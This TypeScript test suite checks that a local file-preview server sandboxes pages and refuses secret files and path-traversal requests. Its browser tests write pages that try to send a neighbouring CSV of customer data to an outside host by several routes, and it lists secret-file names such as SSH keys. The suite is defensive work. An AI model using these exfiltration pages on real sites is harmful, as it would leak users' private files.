import assert from 'node:assert/strict';
import { execFile, execFileSync, spawn } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { after, before, test } from 'node:test';
import { until } from './testuntil.ts';

const data = fs.mkdtempSync(path.join(os.tmpdir(), 'td-preview-data-'));
process.env.TASKDESK_DATA = data;
const work = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'td-preview-work-')));
const pv = await import('./localbrowser.ts');

fs.mkdirSync(path.join(work, 'site/css'), { recursive: true });
fs.writeFileSync(path.join(work, 'site/index.html'), '<!doctype html><html><head><title>Mock</title></head><body><h1>Hi</h1></body></html>');
fs.writeFileSync(path.join(work, 'site/css/app.css'), 'h1{color:red}');
fs.writeFileSync(path.join(work, 'site/.env'), 'SECRET=1');
fs.writeFileSync(path.join(work, 'site/server.pem'), 'key');
fs.writeFileSync(path.join(work, 'site/notes.md'), '# Plan\n\nSome **bold** <script>alert(1)</script>\n');
fs.writeFileSync(path.join(work, 'site/doc.pdf'), '%PDF-1.4');
fs.writeFileSync(path.join(work, 'site/run.py'), 'print("<b>")');
fs.writeFileSync(path.join(work, 'site/clip & "one".mp4'), 'not really a video');
fs.writeFileSync(path.join(work, 'site/song.mp3'), 'not really a sound');
fs.mkdirSync(path.join(work, 'site/docs'));
fs.writeFileSync(path.join(work, 'site/docs/a.txt'), 'A');
fs.writeFileSync(path.join(work, 'outside.html'), '<p>outside</p>');
fs.symlinkSync(path.join(work, 'outside.html'), path.join(work, 'site/link.html'));
const task = { id: 't1', cwd: work };

let server: http.Server;
let base = '';
before(async () => {
  server = http.createServer((req, res) => pv.serveLocalBrowser(req, res, new URL(req.url ?? '/', 'http://x')));
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r));
  base = `http://127.0.0.1:${(server.address() as { port: number }).port}`;
});
after(() => {
  server.close();
  fs.rmSync(data, { recursive: true, force: true });
  fs.rmSync(work, { recursive: true, force: true });
});
const get = async (p: string, headers: Record<string, string> = {}) => {
  const r = await fetch(base + p, { headers, redirect: 'manual' });
  return { status: r.status, h: r.headers, body: await r.text() };
};

test('a file gets an address under its folder; the same folder keeps its token', () => {
  const a = pv.localBrowserUrlFor(task, 'site/index.html');
  const b = pv.localBrowserUrlFor(task, path.join(work, 'site/notes.md'));
  assert.match(a, /^\/local-browser\/[\w-]{22}\/index\.html$/);
  assert.equal(a.split('/')[2], b.split('/')[2]);
  assert.match(pv.localBrowserUrlFor(task, path.join(work, 'site')), /^\/local-browser\/[\w-]{22}\/$/);
  // Another task: a token of its own.
  assert.notEqual(pv.localBrowserUrlFor({ id: 't2', cwd: work }, 'site/index.html').split('/')[2], a.split('/')[2]);
  assert.ok(JSON.parse(fs.readFileSync(path.join(data, 'local-browser.json'), 'utf8')).length >= 2);
});

test('~/ is the home given with the task, not a folder named ~ in the task folder', () => {
  const viaHome = pv.localBrowserUrlFor({ ...task, home: work }, '~/site/index.html');
  assert.equal(viaHome, pv.localBrowserUrlFor(task, path.join(work, 'site/index.html')));
  assert.throws(() => pv.localBrowserUrlFor({ ...task, home: work }, '~/nope.html'), new RegExp(`${path.join(work, 'nope.html')} does not exist`));
});

test('refused at once: missing files, secrets, a home or / as a whole', () => {
  assert.throws(() => pv.localBrowserUrlFor(task, 'nope.html'), /does not exist/);
  assert.throws(() => pv.localBrowserUrlFor(task, 'site/.env'), /hidden or secret/);
  assert.throws(() => pv.localBrowserUrlFor(task, 'site/server.pem'), /hidden or secret/);
  assert.throws(() => pv.localBrowserUrlFor(task, '/'), /too wide/);
  assert.throws(() => pv.localBrowserUrlFor(task, work, [work]), /too wide/);
  // A single file right in a home is shown alone, never its folder.
  const alone = pv.localBrowserUrlFor(task, 'outside.html', [work]);
  assert.match(alone, /^\/local-browser\/[\w-]+\/$/);
  assert.equal(pv.resolveLocalBrowser(alone).kind, 'file');
  assert.equal(pv.resolveLocalBrowser(`${alone}site/index.html`).kind, 'missing');
});

test('HTML runs in the sandbox, with the shim first', async () => {
  const r = await get(pv.localBrowserUrlFor(task, 'site/index.html'));
  assert.equal(r.status, 200);
  assert.match(r.h.get('content-security-policy') ?? '', /^sandbox allow-scripts/);
  assert.doesNotMatch(r.h.get('content-security-policy') ?? '', /allow-same-origin/);
  assert.equal(r.h.get('x-content-type-options'), 'nosniff');
  assert.equal(r.h.get('access-control-allow-origin'), '*');
  assert.match(r.body, /^<!doctype html><html><head><script>\(function\(\)\{/);
  assert.ok(r.body.indexOf('<title>Mock</title>') > r.body.indexOf('</script>'));
});

test('the files next to it load; a folder opens its index, or lists its files', async () => {
  const dir = pv.localBrowserUrlFor(task, 'site');
  const css = await get(`${dir}css/app.css`);
  assert.equal(css.body, 'h1{color:red}');
  assert.match(css.h.get('content-type') ?? '', /^text\/css/);
  assert.equal(css.h.get('content-security-policy'), null);
  assert.match((await get(dir)).body, /<title>Mock<\/title>/);
  const noSlash = await get(dir + 'docs');
  assert.equal(noSlash.status, 301);
  assert.equal(noSlash.h.get('location'), `${dir}docs/`);
  const list = await get(`${dir}docs/`);
  assert.match(list.body, /<a href="a.txt">a.txt<\/a>/);
  const top = pv.localBrowserUrlFor(task, 'site/docs/a.txt');
  assert.ok(!(await get(top.replace(/a\.txt$/, ''))).body.includes('.env'));
});

test('never served: .., hidden files, secrets, links that lead out of the folder, unknown tokens', async () => {
  const dir = pv.localBrowserUrlFor(task, 'site');
  for (const p of [`${dir}../outside.html`, `${dir}%2e%2e/outside.html`, `${dir}.env`, `${dir}server.pem`, `${dir}link.html`, `${dir}css/../.env`, '/local-browser/AAAAAAAAAAAAAAAAAAAAAA/index.html', `${dir}%00`]) {
    assert.equal((await get(p)).status, 404, p);
  }
  const list = await get(dir.replace(/\/$/, '/') + '?');
  assert.ok(!list.body.includes('server.pem'));
  assert.equal((await fetch(base + dir, { method: 'POST' })).status, 405);
});

test('Markdown becomes a page; HTML in it stays text; ?raw=1 and fetches get the file', async () => {
  const url = pv.localBrowserUrlFor(task, 'site/notes.md');
  const r = await get(url);
  assert.match(r.h.get('content-type') ?? '', /^text\/html/);
  assert.match(r.body, /<title>Plan<\/title>/);
  assert.match(r.body, /<strong>bold<\/strong>/);
  assert.ok(!r.body.includes('<script>alert'));
  assert.ok(r.body.includes('&lt;script&gt;alert(1)'));
  assert.equal((await get(`${url}?raw=1`)).body, '# Plan\n\nSome **bold** <script>alert(1)</script>\n');
  assert.match((await get(url, { 'sec-fetch-dest': 'empty' })).h.get('content-type') ?? '', /^text\/plain/);
  const code = await get(pv.localBrowserUrlFor(task, 'site/run.py'));
  assert.match(code.body, /<pre>print\(&quot;&lt;b&gt;&quot;\)<\/pre>/);
});

test('a PDF opens in the pdf.js viewer page; ?raw=1 is the file itself, without the sandbox, with ranges', async () => {
  const url = pv.localBrowserUrlFor(task, 'site/doc.pdf');
  const page = await get(url, { 'sec-fetch-dest': 'iframe' });
  assert.match(page.h.get('content-type') ?? '', /^text\/html/);
  assert.match(page.h.get('content-security-policy') ?? '', /sandbox allow-scripts/);
  const token = url.split('/')[2];
  assert.ok(page.body.includes(`/local-browser/${token}/_dreamshift/pdfjs/`), 'the viewer loads pdf.js under the same token');
  const r = await get(`${url}?raw=1`);
  assert.equal(r.h.get('content-type'), 'application/pdf');
  assert.equal(r.h.get('content-security-policy'), null);
  const part = await get(`${url}?raw=1`, { range: 'bytes=1-3' });
  assert.equal(part.status, 206);
  assert.equal(part.body, 'PDF');
  // A page's own fetch (not a page) gets the file too.
  assert.equal((await get(url, { 'sec-fetch-dest': 'empty' })).h.get('content-type'), 'application/pdf');
});

test('pdf.js files are served under a known token only, and only the viewer’s own files', async () => {
  const token = pv.localBrowserUrlFor(task, 'site/doc.pdf').split('/')[2];
  const lib = await get(`/local-browser/${token}/_dreamshift/pdfjs/build/pdf.min.mjs`);
  assert.equal(lib.status, 200);
  assert.match(lib.h.get('content-type') ?? '', /^text\/javascript/);
  assert.equal(lib.h.get('access-control-allow-origin'), '*');
  assert.equal((await get(`/local-browser/${token}/_dreamshift/pdfjs/build/pdf.worker.min.mjs`)).status, 200);
  // The segment before the rename stays served until 2027-06-30 (localbrowser.ts): a viewer opened before an update.
  assert.equal((await get(`/local-browser/${token}/_taskdesk/pdfjs/build/pdf.worker.min.mjs`)).status, 200);
  assert.equal((await get(`/local-browser/${token}/_dreamshift/pdfjs/package.json`)).status, 404);
  assert.equal((await get(`/local-browser/${token}/_dreamshift/pdfjs/../../package.json`)).status, 404);
  for (const name of ['constructor', '__proto__', 'toString']) {
    assert.equal((await get(`/local-browser/${token}/_dreamshift/${name}/x`)).status, 404, name);
  }
  assert.equal((await get(`/local-browser/AAAAAAAAAAAAAAAAAAAAAA/_dreamshift/pdfjs/build/pdf.min.mjs`)).status, 404);
});

test('the shim is one script that parses, and goes in whatever shape the page has', () => {
  const shim = pv.shimOf();
  const js = shim.replace(/^<script>/, '').replace(/<\/script>$/, '');
  assert.doesNotThrow(() => new Function(js));
  assert.ok(!js.includes('</script'), 'the picker source never ends the script early');
  assert.equal(pv.withShim('<html lang="en"><body>x</body></html>', 'S'), '<html lang="en">S<body>x</body></html>');
  assert.equal(pv.withShim('<!DOCTYPE html><p>x', 'S'), '<!DOCTYPE html>S<p>x');
  assert.equal(pv.withShim('<p>x', 'S'), 'S<p>x');
  // No closing '>': linear, not quadratic (a 200k page of "<head" took seconds before).
  { const t = Date.now(); pv.withShim('<head'.repeat(40_000), 'S'); assert.ok(Date.now() - t < 500); }
  assert.equal(pv.withShim('<HEAD><title>t</title>', 'S'), '<HEAD>S<title>t</title>');
});

test('a video or a sound opens in a player that does not start by itself and can be quieted', async () => {
  const url = pv.localBrowserUrlFor(task, 'site/clip & "one".mp4');
  const r = await get(url, { 'sec-fetch-dest': 'iframe' });
  assert.equal(r.h.get('content-type')?.split(';')[0], 'text/html');
  assert.match(r.body, /<video controls[^>]*src="clip%20%26%20%22one%22\.mp4\?raw=1"/);
  assert.doesNotMatch(r.body, /autoplay/i);
  assert.match(r.body, /kind==="quiet"/, 'the shim pauses it while the pane is hidden');
  const raw = await get(`${url}?raw=1`);
  assert.equal(raw.h.get('content-type'), 'video/mp4');
  assert.equal(raw.body, 'not really a video');
  // The player's own fetch of the file (not a page) gets the file, also without ?raw=1.
  assert.equal((await get(url, { 'sec-fetch-dest': 'video' })).body, 'not really a video');
  const song = await get(pv.localBrowserUrlFor(task, 'site/song.mp3'), { 'sec-fetch-dest': 'iframe' });
  assert.match(song.body, /<audio controls[^>]*src="song\.mp3\?raw=1"/);
});

test('a video or sound opened alone from a home folder loads its media from ?raw=1', async () => {
  fs.writeFileSync(path.join(work, 'lone-clip.mp4'), 'solo video');
  fs.writeFileSync(path.join(work, 'lone-song.mp3'), 'solo audio');
  for (const [file, tag, type, content] of [
    ['lone-clip.mp4', 'video', 'video/mp4', 'solo video'],
    ['lone-song.mp3', 'audio', 'audio/mpeg', 'solo audio'],
  ] as const) {
    const url = pv.localBrowserUrlFor(task, file, [work]);
    const page = await get(url, { 'sec-fetch-dest': 'iframe' });
    assert.equal(page.status, 200);
    const src = new RegExp(`<${tag}[^>]*src="([^"]+)"`).exec(page.body)?.[1];
    assert.equal(src, '?raw=1');
    const resolved = new URL(src!, `http://x${url}`);
    const media = await get(resolved.pathname + resolved.search, { 'sec-fetch-dest': tag });
    assert.equal(media.status, 200);
    assert.equal(media.h.get('content-type'), type);
    assert.equal(media.body, content);
  }
});

test('secret names', () => {
  for (const n of ['.git/config', 'a/.ssh/id_rsa', 'id_ed25519', 'x.key', 'prod.env', 'credentials.json', 'node_modules/x/index.js', 'secrets.yaml', 'db.sqlite'])
    assert.ok(pv.secretName(n), n);
  for (const n of ['index.html', 'keyboard.svg', 'environment.md', 'docs/a.txt']) assert.ok(!pv.secretName(n), n);
});

test('a deleted task takes its tokens along', () => {
  const url = pv.localBrowserUrlFor({ id: 'gone', cwd: work }, 'site/index.html');
  assert.equal(pv.resolveLocalBrowser(url).kind, 'file');
  pv.forgetLocalBrowser('gone');
  assert.equal(pv.resolveLocalBrowser(url).kind, 'missing');
});

test('who may see it: the caller decides per task (the web: whoever may read the task)', async () => {
  const url = pv.localBrowserUrlFor(task, 'site/index.html');
  const res = await new Promise<number>((resolve) => {
    const s = http.createServer((req, r) => pv.serveLocalBrowser(req, r, new URL(req.url ?? '/', 'http://x'), () => false));
    s.listen(0, '127.0.0.1', async () => {
      const r = await fetch(`http://127.0.0.1:${(s.address() as { port: number }).port}${url}`);
      s.close();
      resolve(r.status);
    });
  });
  assert.equal(res, 404);
});

test('a page sends nothing out: everything it loads comes from its own address or the public libraries', async () => {
  const cdns = new Set(pv.PAGE_CDNS.split(' '));
  const sources = (csp: string) => new Map(csp.split(';').map((d) => d.trim().split(/\s+/)).map(([name, ...src]) => [name!, src]));
  const own = (src: string) => ["'self'", 'data:', 'blob:', "'unsafe-inline'", "'unsafe-eval'", "'wasm-unsafe-eval'"].includes(src) || cdns.has(src);
  // Pages made here (Markdown, text, a folder's list) run the shim alone, by its hash (so no inline script and no
  // `javascript:` link of a Markdown file runs); their pictures may come from anywhere.
  const site = pv.localBrowserUrlFor(task, 'site/index.html').replace(/index\.html$/, '');
  for (const [file, made] of [['site/index.html', false], ['site/notes.md', true], ['site/run.py', true], ['site/docs/', true], ['docs/a.txt', true]] as const) {
    // docs/a.txt: a page in a folder below the token's own.
    const url = file.startsWith('site/') ? pv.localBrowserUrlFor(task, file) : site + file;
    const r = await get(url);
    // Two policies: the page's own, and its reads.
    const [page, reads, ...more] = (r.h.get('content-security-policy') ?? '').split(',');
    assert.deepEqual(more, [], file);
    const d = sources(page!);
    assert.ok(d.has('default-src'), file);
    assert.ok(!d.get('sandbox')!.some((f) => f.startsWith('allow-popups') || f.startsWith('allow-top-navigation') || f === 'allow-same-origin'), `${file}: ${d.get('sandbox')}`);
    if (made) assert.deepEqual(d.get('script-src')?.map((x) => /^'sha256-[\w+/=]+'$/.test(x)), [true], file);
    for (const [name, src] of d) {
      if (name === 'sandbox' || name === 'form-action' || name === 'base-uri' || (made && name === 'script-src')) continue;
      for (const s of src) assert.ok(own(s) || (made && name === 'img-src' && s === 'https:'), `${file}: ${name} ${s}`);
    }
    assert.deepEqual(d.get('form-action'), ["'self'"]);
    assert.equal(r.h.get('x-dns-prefetch-control'), 'off');
    const token = url.split('/')[2];
    const dir = file === 'docs/a.txt' ? `/local-browser/${token}/docs/` : `/local-browser/${token}/`;
    const both = (p: string) => [`http://*:*${p}`, `https://*:*${p}`];
    assert.deepEqual([...sources(reads!)], [
      ['connect-src', [...both(dir), `ws://*:*${dir}`, `wss://*:*${dir}`, ...both(`/local-browser/${token}/_dreamshift/`)]],
      ['form-action', both(`/local-browser/${token}/`)],
    ], file);
  }
});

test('the reads of a page: only its own folder, whatever its name holds', () => {
  const t = 'AbCdEfGhIjKlMnOpQrStUv';
  assert.equal(pv.readScope(`/local-browser/${t}/docs/a.html`), `connect-src http://*:*/local-browser/${t}/docs/ https://*:*/local-browser/${t}/docs/ ws://*:*/local-browser/${t}/docs/ wss://*:*/local-browser/${t}/docs/ http://*:*/local-browser/${t}/_dreamshift/ https://*:*/local-browser/${t}/_dreamshift/; form-action http://*:*/local-browser/${t}/ https://*:*/local-browser/${t}/`);
  assert.equal(pv.readScope(`/preview/${t}/a.html`), `connect-src http://*:*/preview/${t}/ https://*:*/preview/${t}/ ws://*:*/preview/${t}/ wss://*:*/preview/${t}/ http://*:*/preview/${t}/_dreamshift/ https://*:*/preview/${t}/_dreamshift/; form-action http://*:*/preview/${t}/ https://*:*/preview/${t}/`);
  // A folder name with characters that would end or split the policy stays one source.
  const odd = pv.readScope("/local-browser/AbCdEfGhIjKlMnOpQrStUv/a;b,c d'(x)/p.html").split('; ')[0]!;
  assert.equal(odd.split(/\s+/).length, 7, odd);
  assert.ok(!/[;,]/.test(odd), odd);
  assert.match(odd, /a%3Bb%2Cc%20d%27%28x%29\//);
  assert.equal(pv.readScope('/api/x'), "connect-src 'none'");
});

test('a slash written as %2F or %5C, or a name the clients take for a widget page, is not a file of a folder', async () => {
  const dir = path.join(work, 'names');
  fs.mkdirSync(path.join(dir, 'sub'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'sub', 'a.html'), 'x');
  fs.writeFileSync(path.join(dir, 'chart.widget.html'), 'x');
  fs.writeFileSync(path.join(dir, 'index.html'), 'x');
  const site = pv.localBrowserUrlFor(task, 'names/index.html').replace(/index\.html$/, '');
  assert.equal((await get(`${site}sub/a.html`)).status, 200);
  for (const bad of ['sub%2Fa.html', 'sub%2fa.html', 'sub%5Ca.html', 'chart.widget.html']) assert.equal((await get(site + bad)).status, 404, bad);
});

test('the frame page around a page keeps it at its own token, and shows only pages of that token', async () => {
  const url = pv.localBrowserUrlFor(task, 'site/index.html');
  const scope = url.slice(0, url.lastIndexOf('/') + 1);
  const frame = (u: string) => get(`${scope}_dreamshift/frame.html?u=${encodeURIComponent(u)}`);
  const r = await frame(url);
  assert.equal(r.status, 200);
  assert.match(r.body, new RegExp(`<iframe id="f" title="" src="${url.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}"`));
  const [own, kept] = (r.h.get('content-security-policy') ?? '').split(',');
  assert.match(own!, /^sandbox allow-scripts allow-forms allow-modals allow-downloads allow-pointer-lock; default-src 'none';/);
  assert.match(own!, /frame-src 'self'/);
  assert.match(own!, /script-src 'sha256-[\w+/=]+'/);
  assert.equal(kept!.trim(), `frame-src *:*${scope}`);
  for (const bad of ['/local-browser/ZyXwVuTsRqPoNmLkJiHgFe/index.html', 'https://example.org/', `${scope}_dreamshift/frame.html?u=x`, `${scope}a b.html`, ''])
    assert.equal((await frame(bad)).status, 404, bad);
  // Only who may see the task's files.
  const denied = await new Promise<number>((resolve) => {
    const s = http.createServer((req, res) => pv.serveLocalBrowser(req, res, new URL(req.url ?? '/', 'http://x'), () => false));
    s.listen(0, '127.0.0.1', async () => {
      const x = await fetch(`http://127.0.0.1:${(s.address() as { port: number }).port}${scope}_dreamshift/frame.html?u=${encodeURIComponent(url)}`);
      s.close();
      resolve(x.status);
    });
  });
  assert.equal(denied, 404);
});

test('in a real browser, a page that reads the file next to it cannot send it to another host', async (t) => {
  const chrome = [process.env.CHROME_BIN, '/usr/bin/google-chrome-stable', '/usr/bin/google-chrome', '/usr/bin/chromium', '/usr/bin/chromium-browser', '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome'].find((p) => p && fs.existsSync(p));
  if (!chrome) return t.skip('no Chrome on this computer');
  const dir = path.join(work, 'neighbour');
  fs.mkdirSync(dir, { recursive: true });
  const seen: string[] = [];
  const outside = http.createServer((req, res) => {
    seen.push(req.url ?? '');
    res.writeHead(200, { 'content-type': 'image/gif', 'access-control-allow-origin': '*' }).end();
  });
  await new Promise<void>((r) => outside.listen(0, '127.0.0.1', r));
  const away = `http://127.0.0.1:${(outside.address() as { port: number }).port}`;
  fs.writeFileSync(path.join(dir, 'customers.csv'), 'name,email\nAda,ada@example.com');
  fs.writeFileSync(path.join(dir, 'ok.gif'), 'GIF89a');
  fs.writeFileSync(
    path.join(dir, 'index.html'),
    `<!doctype html><html><head><title>t</title></head><body><script>
fetch('customers.csv').then((r) => r.text()).then((t) => {
  const d = encodeURIComponent(t), add = (tag, attrs) => document.body.appendChild(Object.assign(document.createElement(tag), attrs));
  add('img', { src: 'ok.gif?d=' + d });
  add('img', { src: '${away}/img?d=' + d });
  document.head.appendChild(Object.assign(document.createElement('link'), { rel: 'stylesheet', href: '${away}/css?d=' + d }));
  document.head.appendChild(Object.assign(document.createElement('script'), { src: '${away}/js?d=' + d }));
  add('iframe', { src: '${away}/frame?d=' + d });
  add('video', { src: '${away}/media?d=' + d });
  new FontFace('x', 'url(${away}/font?d=' + d + ')').load().catch(() => {});
  fetch('${away}/fetch?d=' + d).catch(() => {});
});
</script></body></html>`,
  );
  const own: string[] = [];
  const self = http.createServer((req, res) => {
    own.push(req.url ?? '');
    pv.serveLocalBrowser(req, res, new URL(req.url ?? '/', 'http://x'));
  });
  await new Promise<void>((r) => self.listen(0, '127.0.0.1', r));
  // The same page without the policy: it does reach the other host, so an empty list below means blocked, not unreachable.
  const plain = http.createServer((req, res) => {
    const f = path.join(dir, new URL(req.url ?? '/', 'http://x').pathname.slice(1) || 'index.html');
    res.writeHead(200, { 'access-control-allow-origin': '*' }).end(fs.existsSync(f) ? fs.readFileSync(f) : '');
  });
  await new Promise<void>((r) => plain.listen(0, '127.0.0.1', r));
  const profile = fs.mkdtempSync(path.join(os.tmpdir(), 'td-preview-chrome-'));
  const open = (url: string) =>
    new Promise<void>((resolve) => execFile(chrome, ['--headless=new', '--no-sandbox', '--disable-gpu', `--user-data-dir=${profile}`, '--virtual-time-budget=3000', '--dump-dom', url], { timeout: 60_000 }, () => resolve()));
  try {
    await open(`http://127.0.0.1:${(plain.address() as { port: number }).port}/index.html`);
    assert.ok(seen.some((u) => u.startsWith('/img?d=')), `without the policy the other host is reached: ${seen.join(' ')}`);
    seen.length = 0;
    const base = `http://127.0.0.1:${(self.address() as { port: number }).port}`;
    await open(base + pv.localBrowserUrlFor(task, 'neighbour/index.html'));
    // The page ran and read its neighbour: its own picture asked with the file's text.
    assert.ok(own.some((u) => u.includes('ok.gif?d=') && u.includes('ada%40example.com')), own.join(' '));
    assert.deepEqual(seen, []);
  } finally {
    self.close();
    plain.close();
    outside.close();
    fs.rmSync(profile, { recursive: true, force: true });
  }
});

test('in a real browser, a page in its frame stays at its own address and reads only its own folder', async (t) => {
  const chrome = [process.env.CHROME_BIN, '/usr/bin/google-chrome-stable', '/usr/bin/google-chrome', '/usr/bin/chromium', '/usr/bin/chromium-browser', '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome'].find((p) => p && fs.existsSync(p));
  if (!chrome) return t.skip('no Chrome on this computer');
  const { frameWrap } = await import('../web/framehost.ts');
  const dir = path.join(work, 'framed');
  fs.mkdirSync(path.join(dir, 'sub'), { recursive: true });
  const seen: string[] = [];
  const outside = http.createServer((req, res) => {
    seen.push(req.url ?? '');
    res.writeHead(200, { 'content-type': 'text/html' }).end('away');
  });
  await new Promise<void>((r) => outside.listen(0, '127.0.0.1', r));
  const away = `http://127.0.0.1:${(outside.address() as { port: number }).port}`;
  const page = (head: string) => `<!doctype html><html><head><title>t</title>${head}</head><body>x</body></html>`;
  fs.writeFileSync(path.join(dir, 'secret.txt'), 'TOPSECRET');
  fs.writeFileSync(path.join(dir, 'go.html'), page(`<script>addEventListener('load', () => { location.href = '${away}/nav?d=x'; });</script>`));
  fs.writeFileSync(path.join(dir, 'refresh.html'), page(`<meta http-equiv="refresh" content="0;url=${away}/meta?d=x">`));
  fs.writeFileSync(path.join(dir, 'stay.html'), page(`<script>addEventListener('load', () => { location.href = 'next.html'; });</script>`));
  fs.writeFileSync(path.join(dir, 'next.html'), page(''));
  fs.writeFileSync(path.join(dir, 'sub/own.txt'), 'OWNTEXT');
  const report = (what: string, file: string) => `fetch('${file}').then((r) => r.text()).then((t) => t, () => 'ERR').then((t) => { new Image().src = 'rep.gif?${what}=' + t; });`;
  fs.writeFileSync(path.join(dir, 'sub/read.html'), page(`<script>${report('own', 'own.txt')}${report('up', '../secret.txt')}</script>`));
  const own: string[] = [];
  const self = http.createServer((req, res) => {
    const u = new URL(req.url ?? '/', 'http://x');
    own.push(req.url ?? '');
    // The pane: a page of the app that frames what it is given.
    if (u.pathname === '/top.html') return void res.writeHead(200, { 'content-type': 'text/html' }).end(`<iframe src="${u.searchParams.get('f')!.replace(/"/g, '&quot;')}"></iframe>`);
    pv.serveLocalBrowser(req, res, u);
  });
  await new Promise<void>((r) => self.listen(0, '127.0.0.1', r));
  const base = `http://127.0.0.1:${(self.address() as { port: number }).port}`;
  const profile = fs.mkdtempSync(path.join(os.tmpdir(), 'td-preview-chrome-'));
  const open = (src: string) =>
    new Promise<void>((resolve) => execFile(chrome, ['--headless=new', '--no-sandbox', '--disable-gpu', `--user-data-dir=${profile}`, '--virtual-time-budget=3000', '--dump-dom', `${base}/top.html?f=${encodeURIComponent(src)}`], { timeout: 60_000 }, () => resolve()));
  const openTop = (src: string) =>
    new Promise<void>((resolve) => execFile(chrome, ['--headless=new', '--no-sandbox', '--disable-gpu', `--user-data-dir=${profile}`, '--virtual-time-budget=3000', '--dump-dom', `${base}${src}`], { timeout: 60_000 }, () => resolve()));
  const at = (file: string) => pv.localBrowserUrlFor(task, `framed/${file}`);
  try {
    // Framed directly, the page does reach the other host: an empty list below means kept in, not unreachable.
    await open(at('go.html'));
    assert.ok(seen.some((u) => u.startsWith('/nav?d=')), `without the frame page the other host is reached: ${seen.join(' ')}`);
    seen.length = 0;
    await open(frameWrap(at('go.html')));
    await open(frameWrap(at('refresh.html')));
    assert.deepEqual(seen, []);
    // Within its own token it moves on as before.
    await open(frameWrap(at('stay.html')));
    assert.ok(own.some((u) => u.endsWith('/next.html')), own.join(' '));
    // Its scripts read its own folder, not the one above it (that read is never even asked for).
    own.length = 0;
    await open(frameWrap(at('sub/read.html')));
    assert.ok(own.some((u) => u.includes('rep.gif?own=OWNTEXT')), own.join(' '));
    assert.ok(own.some((u) => u.includes('rep.gif?up=ERR')), own.join(' '));
    assert.ok(!own.some((u) => u.includes('secret.txt')), own.join(' '));
    // Shown on its own (as on a phone), a form sends only to the page's own token: not to another host, not to
    // another token on the same server.
    const other = pv.localBrowserUrlFor(task, 'site/index.html');
    const form = (name: string, action: string) =>
      fs.writeFileSync(path.join(dir, name), page(`<form id="f" method="post" action="${action}"><input name="d" value="x"></form><script>addEventListener('load', () => document.getElementById('f').submit());</script>`));
    form('form-away.html', `${away}/form`);
    form('form-other.html', `${other}?from=form`);
    form('form-own.html', 'next.html?from=form');
    own.length = 0;
    for (const f of ['form-away.html', 'form-other.html', 'form-own.html']) await openTop(at(f));
    assert.deepEqual(seen, []);
    assert.ok(own.some((u) => u.endsWith('/next.html?from=form')), own.join(' '));
    assert.ok(!own.some((u) => u.includes('?from=form') && !u.endsWith('/next.html?from=form')), own.join(' '));
  } finally {
    self.close();
    outside.close();
    fs.rmSync(profile, { recursive: true, force: true });
  }
});

test('in a real browser, a person\'s click on a link to elsewhere opens outside; a script\'s click opens nothing', async (t) => {
  const { chromeBin, withChrome } = await import('./testchrome.ts');
  if (!chromeBin) return t.skip('no Chrome on this computer');
  const { frameWrap } = await import('../web/framehost.ts');
  const dir = path.join(work, 'clicks');
  fs.mkdirSync(dir, { recursive: true });
  const link = (href: string, extra = '') => `<a id="a" href="${href}"${extra} style="position:fixed;left:0;top:0;width:200px;height:100px;display:block">go</a>`;
  fs.writeFileSync(path.join(dir, 'out.html'), `<!doctype html><title>t</title>${link('https://example.org/docs')}`);
  fs.writeFileSync(path.join(dir, 'blank.html'), `<!doctype html><title>t</title>${link('next.html', ' target="_blank"')}`);
  fs.writeFileSync(path.join(dir, 'next.html'), '<!doctype html><title>next</title>');
  fs.writeFileSync(path.join(dir, 'script.html'), `<!doctype html><title>t</title>${link('https://example.org/x')}<script>addEventListener('load', () => document.getElementById('a').click());</script>`);
  const own: string[] = [];
  const self = http.createServer((req, res) => {
    const u = new URL(req.url ?? '/', 'http://x');
    own.push(req.url ?? '');
    // The pane: frames what it is given and notes what the page asks it to open.
    if (u.pathname === '/top.html')
      return void res
        .writeHead(200, { 'content-type': 'text/html' })
        .end(`<body style="margin:0"><iframe style="border:0;width:400px;height:200px" src="${u.searchParams.get('f')!.replace(/"/g, '&quot;')}"></iframe><script>addEventListener('message', (e) => { if (e.data && e.data.taskdesk === 1 && e.data.kind === 'open') new Image().src = '/got?u=' + encodeURIComponent(e.data.url); if (e.data && e.data.taskdesk === 1 && e.data.kind === 'page') new Image().src = '/ready?u=' + encodeURIComponent(e.data.url); });</script></body>`);
    pv.serveLocalBrowser(req, res, u);
  });
  await new Promise<void>((r) => self.listen(0, '127.0.0.1', r));
  const base = `http://127.0.0.1:${(self.address() as { port: number }).port}`;
  const at = (file: string) => frameWrap(pv.localBrowserUrlFor(task, `clicks/${file}`));
  try {
    await withChrome([], async ({ cdp }) => {
      const show = async (file: string, click: false | (() => boolean)) => {
        own.length = 0;
        const { targetId } = await cdp.call<{ targetId: string }>('Target.createTarget', { url: `${base}/top.html?f=${encodeURIComponent(at(file))}` });
        const { sessionId } = await cdp.call<{ sessionId: string }>('Target.attachToTarget', { targetId, flatten: true });
        // The page's script said where it is (through the frame page): it listens for clicks by now.
        await until(`${file} ready`, () => own.some((u) => u.startsWith('/ready?u=') && decodeURIComponent(u).endsWith(`/${file}`)), 10_000);
        // A person's click; on a busy machine the frame may not take the first one yet, so click again until `done`.
        if (click)
          for (let i = 0; i < 4 && !click(); i++) {
            for (const type of ['mousePressed', 'mouseReleased']) await cdp.call('Input.dispatchMouseEvent', { type, x: 50, y: 40, button: 'left', clickCount: 1 }, sessionId);
            await until(`${file}: the click`, click, 4_000).catch(() => {});
          }
        return targetId;
      };
      const close = (targetId: string) => cdp.call('Target.closeTarget', { targetId });
      await close(await show('out.html', () => own.some((u) => u.startsWith('/got?u='))).then(async (id) => {
        await until('the open request', () => own.some((u) => u.startsWith('/got?u=')), 10_000);
        return id;
      }));
      assert.ok(own.includes(`/got?u=${encodeURIComponent('https://example.org/docs')}`), own.join(' '));
      // A link that opens a new window stays in the pane (no popups there).
      const blank = await show('blank.html', () => own.some((u) => u.endsWith('/next.html')));
      await until('next.html in place', () => own.some((u) => u.endsWith('/next.html')), 10_000);
      await close(blank);
      // A script's own click: nothing to open.
      await show('script.html', false);
      // allow: nothing may ask to open within 800 ms of the page's own click
      await new Promise((r) => setTimeout(r, 800));
      assert.ok(!own.some((u) => u.startsWith('/got')), own.join(' '));
    });
  } finally {
    self.close();
  }
});

